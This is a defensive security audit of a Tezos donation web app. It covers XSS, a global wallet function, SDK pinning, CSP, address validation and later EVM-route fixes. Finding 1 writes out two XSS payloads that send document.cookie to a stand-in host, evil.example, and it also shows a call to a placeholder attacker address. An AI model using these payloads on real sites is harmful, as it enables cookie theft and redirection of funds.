# Sprinkler X — Adversarial Security Audit

> Inherited from Sprinkler, the original Tezos-only app this project was
> forked from. Everything below describes that codebase; the Tezos X additions
> (cross-runtime payouts, EVM wallets, `0x` recipients) get their own section
> as they land.

Scope: the client-side app as it stands after the single-file → multi-file
split (`index.html`, `css/style.css`, `js/*.js`). The split was a mechanical
refactor — no logic changed — so every finding below already existed in the
original `index.html` monofile. Line numbers point at the new files.

Sprinkler X connects a real Tezos wallet and requests a real batched payout, so
the bar here is "can an adversary get the wallet to sign something the user
didn't intend," not just "can they deface the page."

**Status: all five findings below are fixed** as of the `harden-audit-findings`
branch/PR. Each finding keeps its original write-up for context, with a
"**Fixed:**" line added describing the remedy and where to find it. Verified
by re-running the same exploit payloads described below against the patched
code in headless Chromium — see the fix notes for specifics.

Features added since the original audit (campaign browse, `?to=` deep-links,
batched profile lookups, the share link, and a Mainnet-by-default payout) are
reviewed in **Post-audit additions** at the end of this document. They reuse the
hardened paths and add no new required code fix, with one documented
residual-trust note about campaign recipient addresses.

## Summary

| # | Severity | Finding | Status |
|---|----------|---------|--------|
| 1 | **Critical** | Stored XSS via unescaped third-party profile data (name + avatar URL), reachable through 4 render paths | ✅ Fixed |
| 2 | High | Wallet payout primitive (`window.tez.sprinkle`) is a global, callable by any script on the page | ✅ Fixed |
| 3 | High | Wallet SDK loaded from a CDN with only a major-version pin, no integrity check | ✅ Fixed |
| 4 | Medium | No Content-Security-Policy — nothing blocks the payload in #1 from executing | ✅ Fixed |
| 5 | Low | Address format is regex-checked but not checksum-validated | ✅ Fixed |

## 1. Critical — Stored XSS via unescaped third-party profile data

**Where:**
- `js/grid.js:42` — every tile in "Your nine"
- `js/search.js:12` — every live search result row (`rowFound`)
- `js/overlay.js:86` — every row of the confirm-dialog payout table

All three build markup the same unsafe way:

```js
// js/grid.js:42
t.innerHTML = `...<img class="av" src="${c.avatar || avatarSVG(c.id)}"
  onerror="this.onerror=null;this.src='${avatarSVG(c.id)}'" alt="">
  <div class="nm">${c.name}</div>...`;
```

`c.name` and `c.avatar` are not app data — they come straight from public,
self-service profile directories that anyone can register an entry in:
objkt's `holder.alias` / `holder.logo` (`js/api.js` `resolveProfile`, and
`objktSearch`), hack.tez's member `name` / `urls.avatar` (`hacktezSearch`),
and Teztree's `displayName` (`teztreeSearch`). None of it is sanitized before
landing in `innerHTML`.

That gives two independent exploit paths, both real:

**a) Text-node injection via `name`.** Register an objkt alias (or hack.tez
name, or Teztree display name) of e.g. `<img src=x onerror=fetch('//evil.example/x?c='+document.cookie)>`.
Anyone who searches for you, or adds your address, renders that string
straight into a `<div class="nm">…</div>` / `<div class="rn">…</div>` /
`<span class="rcpt-name">…</span>` with no escaping — the payload executes in
the victim's page, mid-flow, while they have a wallet connected.

**b) Attribute-breakout injection via `avatar`/`logo`.** These same three
sites also interpolate the untrusted URL into an `<img src="…">` *unquoted
against injection*:

```html
<img class="av" src="${c.avatar || avatarSVG(c.id)}"
     onerror="this.onerror=null;this.src='...'" alt="">
```

Set your objkt `logo` field to `x" onerror="fetch('//evil.example/steal?c='+document.cookie)` —
no `.tez`/address regex applies to this field, so any string is accepted.
The rendered HTML becomes:

```html
<img class="av" src="x" onerror="fetch('//evil.example/steal?c='+document.cookie)" onerror="this.onerror=null;...">
```

`src="x"` is a broken URL, so `onerror` fires immediately and reliably (a
browser uses the *first* `onerror` attribute it parses) — this one doesn't
even need the victim to notice anything odd, it fires the instant the tile
renders.

**Why this is critical, not cosmetic:** the payout recipients (`creators`,
`js/state.js`) are plain JS objects read again, un-refreshed, at the moment
the user clicks "sprinkle" (`js/overlay.js` `doSprinkle`). Injected script has
the entire page's execution context, including that array — it can rewrite
`c.addr` on a recipient after the user has visually reviewed the confirm
table but before signing, retarget the whole batch, or read `window.tez`
credentials/session state. This is a full fund-redirection primitive hiding
behind a profile picture field.

**Fix direction:** never build these rows with `innerHTML` + template
literals over untrusted fields. Either escape (`textContent` for text nodes,
a proper attribute-escaping helper for the `src`/`data-*` attributes), or
build the DOM with `createElement`/`.textContent`/`.src =` assignments
instead of string concatenation. The `.x` remove-button pattern already used
in `js/grid.js` shows the DOM-API style is already in use elsewhere in the
codebase — the tile/row builders are the outliers.

**Fixed:** added `js/escape.js` (`escapeHTML`), a single helper that escapes
`& < > " '` — safe for both a text-node position and a double-quoted
attribute value, which covers every interpolation site in this codebase.
Applied it to every untrusted field at all three sites: `js/grid.js`
(tile `name`/`avatar`), `js/search.js` (`rowFound`'s `name`/`logo`/`meta`/
`address`, plus `rowManual`/`rowDup` for consistency even though those are
regex-constrained), and `js/overlay.js` (confirm-table `name`/`avatar`).
Verified in headless Chromium: fed a tile both exploit strings from this
writeup directly (`c.name = '<img src=x onerror="...">'`,
`c.avatar = 'x" onerror="...'`) and confirmed neither fired — the rendered
`innerHTML` showed `&lt;img ...&gt;` as inert text, not a live element.

## 2. High — wallet payout primitive is a bare global

`js/wallet.js:28` assigns `window.tez = { connect, getActive, sprinkle, … }`.
`sprinkle(recipients)` takes a raw `[{ addr, mutez }]` array and requests a
signature for it — there is no scoping, origin check, or handshake between
the UI code and this object. Anything with page-script access — the XSS in
finding #1, a misbehaving browser extension, or any future third-party
snippet added to the page — can call
`window.tez.sprinkle([{ addr: 'tz1attacker…', mutez: 999000000 }])` directly
and produce a real wallet signing prompt for attacker-chosen terms, with only
the wallet's own confirmation screen standing in the way (and that screen
shows only a raw operation, not the friendly "9 creators" summary the user
has been trained to trust on this page).

**Fix direction:** at minimum, don't rely on this being unreachable —
treating #1 as the priority fix mostly closes this too. If it's worth
hardening independently, keep the SDK wiring but don't hang the payout
function off `window`; have `js/overlay.js` hold the client reference itself
(e.g. via a module-level import rather than a global).

**Fixed:** `js/wallet.js` no longer touches `window` for anything except the
pre-existing `tez-account`/`CustomEvent` bridge (a one-way, no-argument-of-
consequence signal, not an attacker-invokable primitive). `connect`,
`getActive`, `disconnect`, `setNetwork`, and `sprinkle` are now named exports;
`js/overlay.js` imports them directly (`import * as wallet from './wallet.js'`)
and holds no reference on `window`. `window.tez`/`window.tezError`/the
`tez-ready` event are all gone — replaced with an exported `walletReady()`
promise that resolves once (success or failure) instead of an event that a
listener could in principle miss.

## 3. High — unpinned wallet SDK import (supply chain)

`js/wallet.js:7`:

```js
const { DAppClient } = await import('https://esm.sh/@tezos-x/octez.connect-sdk@5?bundle');
```

`@5` pins only the major version. esm.sh resolves that to whatever `5.x.y` is
current at request time, with no lockfile and no subresource-integrity check
(dynamic `import()` doesn't support one). This module *is* the code that
builds the signing request in `sprinkle()` — a compromised release of the
upstream npm package, or a compromised/MITM'd esm.sh response, silently
changes what every visitor's wallet is asked to sign. There's no way for a
user or the app to detect the substitution.

**Fix direction:** pin an exact version (`@5.x.y`), and consider vendoring
the built module into the repo (it's already loaded as a plain ES module,
so self-hosting is a copy-paste, not a build step) so releases are reviewed
before they reach users, consistent with the "no build step" design.

**Fixed:** pinned to the exact published release, `5.0.4`, via a
`SDK_VERSION` constant in `js/wallet.js` (checked against the npm registry
at fix time). Not vendored — the audit's vendoring suggestion is still open,
noted in the code comment as a further hardening step; pinning the exact
version at least makes every deploy reproducible and any future bump an
explicit, reviewable diff instead of a silent drift.

**Update (2026-11-15):** bumped to `5.0.5`. A
[coordinated advisory](https://forum.tezosagora.org/t/security-advisory-beacon-sdk-octez-connect-pairing-session-vulnerabilities-fixed-in-taquito-v25-1-1-and-the-cost-of-neglected-forks/7230)
covers `@tezos-x/octez.connect-*` `<= 5.0.4`: the SDK accepted unsolicited
pairing responses (anyone who learned the dApp's persistent communication
public key could inject a wallet peer), auto-joined unvalidated Matrix room
invites, and trusted unauthenticated `ChangeAccountRequest` / `Disconnect`
messages. `5.0.5` (published 2026-11-13) ports the upstream fix.

**Update (2026-12-16):** bumped to `5.0.6` (released 2026-12-11 from a signed tag with npm provenance).
It checks sign requests against their signing type, accepts wallet requests and disconnects only from
the connection's own peer, and stops logging connection seeds. None of its behaviour changes affect
this app, which never calls `requestSignPayload` or `sendNotification`.

**Update (2026-12-18): rolled back to `5.0.5`.** With 5.0.6, Kukai web on the Tezos X route opened the
mainnet wallet and was refused (`NETWORK_NOT_SUPPORTED`). 5.0.5 with the Kukai link rewrite below is the
setup that worked. 5.0.5 still has the pairing fix described above. What is given up is 5.0.6's extra
hardening: sign requests checked against their signing type, wallet requests and disconnects accepted only
from the connection's own peer, and no logging of connection seeds. The first two concern calls this app
never makes (`requestSignPayload`, `sendNotification`) or a peer the app paired itself; seed logging goes
to the user's own console. Move to a newer release once Kukai web is shown to open its Previewnet build
with it (`docs/HANDOFF.md`, trap 2).

Impact on Sprinkler X was limited: recipients come from the garden, never from
the connected account, so a swapped account can't redirect a payout, and a
rogue peer can't sign with the user's key. The realistic harm was a spoofed
connected address, a fake "signed" response, or a dropped session. Users who
suspect a stale or injected session can clear `beacon:*` keys in
`localStorage` (or just disconnect) and re-pair.

## 4. Medium — no Content-Security-Policy

Nothing in `index.html` sets a CSP (header or `<meta http-equiv>`). Now that
the app is split into external files with no inline `<script>` blocks, a
strict policy — no `'unsafe-inline'`, `script-src` limited to `'self'` and
`https://esm.sh` — is cheap to add and would directly blunt finding #1: an
injected `onerror="…"` handler or `<script>` tag would simply not execute.
This doesn't fix the underlying injection, but it's a real, low-cost second
layer of defense for a page that signs financial transactions.

**Fixed:** added a `<meta http-equiv="Content-Security-Policy">` in
`index.html` with `script-src 'self' https://esm.sh` and no `'unsafe-inline'`
— the directive that actually matters for finding #1. `connect-src`/`img-src`
are left at the `https:`/`wss:` scheme level rather than an exact host list
(see the inline comment in `index.html` for why: Octez Connect's relay
endpoints aren't documented anywhere verifiable from here, and avatar/logo
hosts are deliberately open). `style-src` allows `'unsafe-inline'` because
the app legitimately sets inline `style="…"` attributes from trusted,
locally-computed numbers (split percentages) — not a finding, just a
pre-existing pattern this policy had to accommodate. Verified in headless
Chromium: the browser's own CSP enforcement blocked an injected inline
`onerror` handler outright, as a second, independent layer behind the
escaping fix. Note `frame-ancestors` isn't in the policy — a `<meta>` CSP
can't carry it (confirmed against Chromium; it's silently ignored there), it
only works as a real HTTP header, which plain GitHub Pages hosting can't
send.

## 5. Low — address format checked, not checksummed

`js/state.js:5` — `makeCreator`'s address test,
`/^(tz1|tz2|tz3|KT1)[1-9A-HJ-NP-Za-km-z]{33}$/`, validates prefix and length
only, not the embedded Base58Check checksum. A mistyped or corrupted address
that happens to match the shape is accepted into "your nine," shown resolved
with a generated identicon, and only fails (if it fails) inside the wallet
at signing time — after the user has already reviewed a full nine-recipient
batch and committed to it mentally. Most wallets do reject a bad checksum
before signing, so this isn't exploitable on its own, but it's a UX/defense-
in-depth gap worth closing at the point of entry.

**Fixed:** added `js/base58check.js` (`isValidTezosAddress`), a real
Base58Check decoder + checksum verifier (Base58 decode via `BigInt`, double
SHA-256 via `crypto.subtle`, no dependencies). `js/api.js`'s `enrichCreator`
now runs it on every resolved address — both the direct-entry path and the
name-resolution path — before doing anything else, and rejects with a clear
`invalid address` status if the checksum doesn't match. Verified against a
known-valid address, the same address with one character flipped (fails),
and confirmed in headless Chromium that a corrupted address is now rejected
locally instead of being shown as a resolved recipient.

---

## Checked and ruled out

For completeness, these were considered and are **not** findings:

- **Duplicate-recipient race in `enrichCreator`** (`js/api.js`): looked for a
  timing window where two creators resolving to the same address in
  parallel (e.g. via paste-many) could both slip past the dup check. Traced
  the `await` points — the dup check always runs synchronously right after
  `c.addr` is set and before any further `await`, so there's no interleaving
  that lets two entries with the same resolved address both pass.
- **`javascript:` URL in avatar `src`**: `c.avatar`/`m.logo` are attacker-
  controlled strings and could be a `javascript:` URI, but browsers don't
  execute `javascript:` URLs in `<img src>` (or in the `Image()` object used
  for canvas export in `js/garden.js`), so this isn't a usable vector beyond
  what's already covered by finding #1's attribute-breakout.
- **GraphQL injection via search input** (`js/api.js` `objktSearch`): the
  query text is passed as a bound GraphQL variable, not interpolated into
  the query string; only `%`/`_`/`\` (Hasura `_ilike` wildcards) are
  stripped, which is sufficient since the value never leaves variable
  context.
- **`payoutMutez` rounding** (`js/overlay.js`): verified the floor-then-
  distribute-remainder logic always sums to exactly the input `pot` in
  mutez, with the remainder (always `< creators.length`) distributed one
  unit at a time — no dust, no over/under-allocation.

---

## Post-audit additions (browse, deep-links, share)

Features added after the original five-finding audit, reviewed against the same
bar ("can an adversary get the wallet to sign something unintended, or inject
script"). All reuse the hardened paths above; none needs a new code fix, with one
documented residual-trust note.

- **`?to=` deep-link prefill** (`js/main.js`, `js/search.js` `addMany`). A URL
  supplies only *recipient identifiers*, never display data: each token runs
  through `makeCreator` (Base58Check-validated per finding #5) or, failing that,
  a strict slug regex (`^[a-z0-9][a-z0-9-]{1,60}$`) before being resolved as a
  TTCrowd campaign. Names, avatars, pot, split, and network are **not** settable
  from the URL, so a link can't inject markup or mislabel a recipient, and can't
  move money on its own — the wallet still signs. The status line is written with
  `textContent`. Checked: `?to=<img src=x onerror=…>` is dropped as an invalid
  token, never rendered.
- **TTCrowd as a third-party data source** (`js/api.js`, `js/search.js`). Campaign
  title/logo flow through the same `escapeHTML` render paths as finding #1
  (`rowCampaign` plus the tile and confirm-table builders); steward names are
  written with `textContent`; the campaign "learn more" href is `escapeHTML`'d
  over an `encodeURIComponent`'d slug. **Residual trust (accepted):** a campaign's
  payout wallet (`tezos_l1_recipient`) now comes from TTCrowd's API over TLS. It's
  validated as a *well-formed* address (finding #5) but trusted as the *correct*
  one — the same class of third-party trust as the CDN in finding #3. If TTCrowd's
  API were compromised or MITM'd, a campaign's recipient could be swapped. This is
  inherent to donating to a directory-listed campaign; it's mitigated by the user
  reviewing the confirm table before the wallet signs, and bounded by `connect-src`
  being TLS-only. Documented as an accepted edge, not remediated in code.
- **Batched objkt profile query** (`js/api.js` `objktProfile` / `flushProfiles`).
  Steward and creator addresses are passed as a **bound** GraphQL variable
  (`holder(where:{address:{_in:$a}})`), never string-interpolated — consistent
  with the GraphQL-injection ruling under "Checked and ruled out."
- **Share link / clipboard** (`js/grid.js`). Builds a `?to=` URL from the
  already-validated garden and copies it via `navigator.clipboard.writeText` (with a
  hidden-`<textarea>` `execCommand` fallback). No external call, no untrusted input,
  output is our own URL.
- **Any head count** (`js/state.js`). A batch is now anywhere from 1 to 100
  recipients, still as **one** operation the wallet forges
  and signs — no splitting into multiple operations. A bigger batch raises the
  stakes of a single swapped address in a pasted or loaded list, so the confirm
  dialog (`js/overlay.js` `confirmWarnings`) flags every recipient that never
  resolved to any name ("double-check those addresses"), and warns when a share is
  under 0.1 XTZ. Both are advisory; recipients are still all shown for review before
  signing. Resolution of a large list is throttled to 6 creators in parallel
  (`js/api.js` `enrichSlot`) so a 100-address paste doesn't burst the public APIs.
- **Saved lists + draft in localStorage** (`js/store.js`, `js/lists.js`,
  `js/draft.js`). Stored entries hold recipient tokens, addresses, names and avatar
  URLs this app wrote. On load, tokens replay through the same `addMany` validation
  path as a paste or `?to=` link (checksum, dedupe, size cap, live re-resolution), so
  stored names/addresses are never trusted for payout. List names and cached
  avatars render escaped, and a cached avatar only renders if it's an `https:` or
  `data:image/` URL. Nothing is sent anywhere; clearing site data clears it.

### Stakes note: Mainnet is now the default

Payouts default to **Mainnet** (`js/config.js`), with the network toggle demoted
to a hidden `t`-key setting. Real funds by default raises the impact of findings
#1–#3 — all of which remain fixed — so the invariant to hold on every future
change is unchanged: **untrusted display data stays escaped, the payout primitive
stays module-scoped (never back on `window`), and recipients are always shown for
review before the wallet signs.**

---

## Tezos X additions (0x recipients, SprinklerTz, Previewnet)

What was added since the sections above, reviewed against the same bar: can an adversary get the
wallet to sign something unintended, or inject script. **This is the author's own review, not an
independent audit**, and it covers the Tezos wallet to Tezos X route only. The EVM wallet route
(`js/evmwallet.js`, `evmtx.js`, `evmsend.js`, `evmcheck.js`, `session.js`, `walletbar.js`, added 10–14 Dec
2026) is reviewed in its own section below (22 Dec 2026). Nothing here has been run on Etherlink mainnet.

### What the new code does to keep the earlier invariants

The three invariants from the stakes note still hold for the new route: untrusted display data stays
escaped, the payout primitive stays module-scoped, and recipients are shown before the wallet signs.

- **One plan, one operation.** `js/plan.js` builds a frozen plan (exact BigInt mutez) when the dialog
  opens. The table, the balance check and the signed operation all come from it. Just before the
  wallet is asked, `js/tezosx.js` `execute()` rebuilds the plan from the live garden and refuses if
  its fingerprint differs from what the dialog showed (`changed`), then checks the built operation
  against the plan line by line (`assertOperationMatchesPlan`: destination, entrypoint, attached
  amount, every recipient, kind and share, and that the shares sum to the pot). A mismatch throws and
  nothing reaches the wallet. Tests hand `execute()` six deliberately wrong operations and confirm
  none is sent (`test/tezosx.test.mjs`).
- **The contract address cannot silently be blank.** An empty address matched its own plan, so
  `execute()` refuses any contract that is not a well-formed `KT1…` before building anything. This
  was found while writing the tests, not by an outside report.
- **`0x` validation is the only line of defense.** Probed on Previewnet, the gateway accepts a wrong
  EIP-55 checksum, an address with no `0x`, and the zero address, and SprinklerTz adds no check of its
  own (`docs/TEZOSX_SPIKES.md`). `js/evm-address.js` refuses all three; a mixed-case address must match
  its checksum exactly, and an all-lowercase or all-uppercase one is accepted but flagged in the dialog
  because a typo in it cannot be detected. Saved lists, drafts and `?to=` links store the checksummed
  token and re-parse it through the same check on load, so a tampered stored address is dropped.
- **Wallet network is checked, not assumed.** `accountOnNet` (`js/config.js`) accepts an account only
  if the wallet reports `tezosx-previewnet` in its network type or name, on connect, before each send,
  and for the event that announces the active account. Temple reports the custom name and Kukai the
  typed form, so either is accepted.
- **Money is exact.** Amounts are BigInt end to end and reach the wallet as JSON `{ "int": "…" }`.
  A mutant that routed an amount through a float is caught by the tests.
- **A second send is not offered when the outcome is unknown.** If the wallet returns a hash but the
  network has not confirmed it within the timeout, the dialog shows the hash and no send button, so a
  further press cannot pay everyone twice. A failed operation is reported as failed.
- **Escaping.** Names and avatars in the new confirm table go through `escapeHTML`. Amounts are
  formatted from BigInt, the short address is derived from a validated address, and the balance row
  and error messages are built with `textContent` and DOM nodes, not markup. The `innerHTML = ''`
  calls only clear a node. `explainSendError` returns fixed strings; the wallet's error text is only
  used to choose among them (plus one validated `0x` address, shortened).
- **CSP unchanged.** No new script host: the Tezos X reads (Michelson RPC, TzKT API) and the
  Web3.bio lookup are plain `fetch` calls already allowed by `connect-src https:`.
- **Names for `0x` addresses are third-party, public and self-service** (`js/evmprofile.js`, Web3.bio),
  the same class of data as the objkt aliases in finding #1, and handled the same way. A name is used
  only if the profile's own address equals the pasted address (a Basename or Farcaster account that
  only links to it is ignored). It is stripped of control, zero-width and bidi-override characters and
  capped at 40 characters, then escaped by the existing tile and dialog code; the avatar must be an
  `https` URL with no quote, angle bracket or space. A hostile name and a `javascript:` avatar were fed
  through the page and ran nothing. **The name is display only and never decides who is paid**, but a
  name can still mislead: anyone can register a look-alike ENS name, and the dialog shows the short
  address under it only when the name differs from it. Check the address, not the name.

### Residual risks and known gaps

- **SprinklerTz's Michelson is formally verified** (Mi-Cho-Coq, 22 Dec 2026, `proofs/README.md`): on success, one
  internal transfer per list entry whose **amount** matches that entry, those amounts sum to `AMOUNT`, and an empty
  list, more than 100 entries or a zero amount is refused. The theorem's `transfer_of` does not state **destinations**
  or gateway calldata (SX-09); those are reviewed in source and checked on testnets (`contracts/test.mjs`, `e2e.mjs`).
  The proof assumes Mi-Cho-Coq matches the Tezos X node and says nothing about the gateway, the EVM side, or the app.
- **The deployed contract is not checked at run time.** `contracts/deployments.json` pins a code hash
  and `deploy.mjs --verify` compares it to the chain, but the page only knows the address in
  `js/config.js` (a test keeps the two in sync). A page served with a different address would send
  funds to it. This is the same trust class as the CDN pin in finding #3.
- **The wallet's operation hash goes into a link.** The page builds `explorer + '/' + hash` from the
  value the wallet returns. The prefix is a fixed `https` URL, so it cannot become a `javascript:`
  link, but a hash with odd characters (`../`, `?`, `#`) could point elsewhere on the explorer. The
  wallet is the signing authority, so this is low.
  **Fixed on the Tezos X route:** `isOperationHash` (`js/chain.js`) requires `o` plus 50 base58
  characters; anything else is reported as "may have been sent, do not send again" and is never
  linked or polled (`test/chain.test.mjs`, `test/tezosx.test.mjs`).
  **Also fixed on the inherited L1 route** (`doSprinkle` in `js/overlay.js`). There the wallet has signed
  by the time the hash comes back, so the success screen is still shown, but an odd hash gets no explorer
  link, and the card's "TX" line shows "—" for it. Nothing else on that route changed.
- **Balance and status come from public, unauthenticated endpoints.** They are advisory: a wrong
  balance can wrongly block or allow a send the wallet would still simulate, and a wrong status could
  mislead the success screen. They cannot change what is signed. An unreadable balance blocks the send
  and shows no number.
- **`js/kukai-link.js` patches `window.open`.** Removed 2026-12-16 and restored unchanged on 2026-12-18
  (from `e06faa5`), with the SDK back on 5.0.5. It is temporary and active only while a Tezos X client
  exists. It wraps the window `window.open` returns, because the SDK opens a blank window and sets its
  location afterwards. It rewrites only URLs that start with exactly `https://wallet.kukai.app` followed
  by the end, `/`, `?` or `#`, and replaces that with a fixed constant from `js/config.js`, never with
  text taken from the URL. Look-alike hosts are tested (`test/kukai-link.test.mjs`).
- **`tz` recipients are paid on Tezos X, not on Tezos L1.** The dialog says so, but a recipient who
  does not know to look there will not see the tez. This is inherent to the design.
- **Funds sent to a `0x` address nobody controls are gone.** Checksum validation catches typos in a
  mixed-case address only. A single-case address is flagged, not blocked.
- **A wallet refusing a send is not always explainable.** Temple returns the node's simulation, which
  the app uses to name a `0x` recipient that cannot receive tez. Kukai returns only
  `PARAMETERS_INVALID`, which is also what it returned for an unfunded wallet, so the app says it does
  not know the cause.
- **Not exercised:** Kukai mobile, Umami, a `0x` smart-contract wallet that accepts tez, a
  100-recipient mixed garden through a real wallet, and Etherlink mainnet. Real wallets that have used
  the route: Temple (three sends on chain) and Kukai web (one send, 2 Dec 2026, checked against the
  chain); each was a small send on a test network. (EVM wallets that have paid, outside this review's
  scope: Rainbow, checked against the chain on 14 Dec, Rabby and MetaMask.)


## EVM wallet route (reviewed 22 Dec 2026)

Same bar as above: can an adversary, a hostile wallet announcement, a bad node answer or an unlucky timing get the
wallet to sign something unintended, show a false result, or inject script. **The author's own review, not an
independent audit.** Files: `js/evmwallet.js`, `evmtx.js`, `evmsend.js`, `evmcheck.js`, `session.js`, `walletbar.js`,
and the EVM branch of `doSprinkleX` in `js/overlay.js`.

### Fixed in this review

- **High: the send could go out on another chain.** `executeEvm` checked the wallet's chain once, then made several
  wallet and node round-trips (balance, gas estimate, account grant, and for MetaMask a permission prompt) before
  `eth_sendTransaction`, which carried no `chainId`. A wallet switched to another network in that window (by the
  person, another tab, or a wallet that switches per site) would sign the same `to` and `value` there: the pot, in that
  chain's 18-decimal coin, to `0xff00…0007`, which nobody controls on other chains. On Ethereum a 9 XTZ pot is 9 ETH.
  The wallet's own screen would show the chain and amount, but the page had said "sprinkle 9 XTZ".
  **Fix** (`js/evmsend.js`): the chain is checked again immediately before each `eth_sendTransaction` (also before
  the 4100 retry), and the transaction names it (`chainId: 0x1f440`), so a wallet that honours the field refuses a
  mismatch itself (Rabby, MetaMask and Rainbow sent with it on Previewnet, owner, 22 Dec). Tests: a wallet that
  leaves Tezos X after the first check is never asked to sign; the sent transaction carries the chain id
  (`test/evmsend.test.mjs`). Mutation cases for both, all caught (22 Dec).
- **Low: a hash for another transaction could be shown as success.** The success screen trusted the receipt of
  whatever hash the wallet returned. A buggy or hostile wallet returning the hash of some other applied transaction
  would have shown "sprinkled" with nothing paid. **Fix:** the receipt's `from` and `to` must be the sender and the
  gateway (case-insensitive); otherwise the result is "may have been sent, do not send again", never success.

### Checked and holds

- **What is signed is what was shown.** `executeEvm` re-plans the live garden and refuses if it differs from the
  dialog (`changed`), builds the transaction, then reads it back (`assertEvmTxMatchesPlan`): gateway, value = pot,
  contract, entrypoint, every recipient's kind, address and share, in order, and the sum. A mismatch throws before the
  wallet is asked; a test hands in a faulty builder and nothing is signed. Mutation run #68: all cases caught.
- **No approvals.** The route sends native value only. There is no token allowance to leave behind.
- **Atomic on chain.** A refusing recipient or a bad sum reverts the whole EVM transaction (receipt status 0, no one
  paid; `docs/TEZOSX_SPIKES.md` questions 2 and 4, case D), so status `0x1` means every share was paid.
- **No double send.** The button is guarded while sending, and a timeout, an unrecognised hash or (now) a mismatched
  receipt disables it with "do not send again".
- **Hashes are checked before use.** Only `0x` + 64 hex is linked or polled (`isTxHash`); the link prefix is the fixed
  Blockscout URL from `js/config.js`.
- **Wallet-supplied text and images.** EIP-6963 names are stripped of control, zero-width and bidi characters and
  capped; icons must be `https` or a base64/SVG `data:image` (only ever used as `img.src`, where an SVG cannot run
  script); the header is built with `textContent`. A wallet's error message is shown with `textContent`.
- **Node reads are advisory.** Balance, gas, the `0x` pre-check and the receipt come from the fixed Tezos X node
  (`net.evmRpc`). A lying node can wrongly block or allow a send, or misreport its outcome, but cannot change what is
  signed. An unreadable balance blocks; an unclear pre-check never does.
- **The 80-recipient cap** is enforced both before building and in the builder.

### Residual risks

- **Wallet announcements are not identities.** Any extension can announce itself as "MetaMask" with MetaMask's icon;
  the name and icon are display only. A malicious extension already has the page, so this adds no new reach.
- **The page and its config are trusted** (gateway, contract, chain id, node URLs in `js/config.js`), as for the
  Tezos route and the CDN pin in finding #3.
- **The EVM node decides what "applied" means** for the success screen (see "Node reads are advisory").
- **Dev tooling:** `npm ci` in `test/` reported 2 high-severity advisories (tests run #68, 22 Dec); cleared by updating `ethers` to 6.18.0 (and with it `ws` to 8.23.1): run #72, "found 0 vulnerabilities". That folder is test
  tooling only and none of it ships with the site; the packages were not identified in this review (`npm audit` there).
